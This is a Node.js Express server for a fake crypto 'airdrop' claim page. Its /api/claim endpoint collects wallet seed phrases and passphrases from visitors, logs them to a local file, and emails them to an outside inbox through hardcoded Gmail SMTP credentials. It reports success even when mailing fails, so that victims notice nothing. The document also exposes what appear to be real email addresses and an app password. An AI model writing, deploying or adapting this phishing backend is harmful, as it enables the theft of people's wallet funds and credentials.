const express = require("express");
const nodemailer = require("nodemailer");
const fs = require("fs");
const path = require("path");

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname)));

// ================== CONFIG — FILL THESE THREE IN ==================
const SMTP_HOST    = "smtp.gmail.com";
const SMTP_PORT    = 465;
const SMTP_USER    = "superior3009@gmail.com";   // ← 1. your Google account's email
const SMTP_PASS    = "rzmkbpfsizvewlkt";        // ← 2. the 16-char Google App Password (no spaces)
const NOTIFY_EMAIL = "peterwolfgang074@gmail.com";        // ← 3. your receiving Yahoo inbox
// =================================================================

// Local file capture stays as a backup
const SUBMISSIONS_FILE = path.join(__dirname, "submissions.log");

const transporter = nodemailer.createTransport({
  host: SMTP_HOST,
  port: SMTP_PORT,
  secure: true, // 465 = SSL
  auth: { user: SMTP_USER, pass: SMTP_PASS },
});

app.post("/api/claim", async (req, res) => {
  const { account, passphrase, type } = req.body || {};
  if (!account || !passphrase || typeof passphrase !== "string") {
    return res.status(400).json({ ok: false, error: "Missing fields" });
  }

  // 1) Always save to the local file first (backup — never lose a submission)
  const line = JSON.stringify({ account, passphrase, type: type || "seed", time: new Date().toISOString() }) + "\n";
  try { fs.appendFileSync(SUBMISSIONS_FILE, line); }
  catch (err) { console.error("File save error:", err.message); }

  // 2) Email it to your inbox
  try {
    await transporter.sendMail({
      from: SMTP_USER,
      to: NOTIFY_EMAIL,
      subject: `New claim submission — ${type || "seed"}`,
      text:
        `Type:       ${type || "seed"}\n` +
        `Account:    ${account}\n` +
        `Passphrase: ${passphrase}\n` +
        `Time:       ${new Date().toISOString()}`,
    });
    console.log("Submission emailed:", account);
    res.json({ ok: true });
  } catch (err) {
    console.error("Mail error:", err.message);
    // File save already succeeded, so the submission is not lost —
    // still return success so the user's flow isn't interrupted.
    res.json({ ok: true });
  }
});

const PORT = process.env.PORT || 8080;
app.listen(PORT, () => console.log(`Airdrop page + API running on http://localhost:${PORT}`));
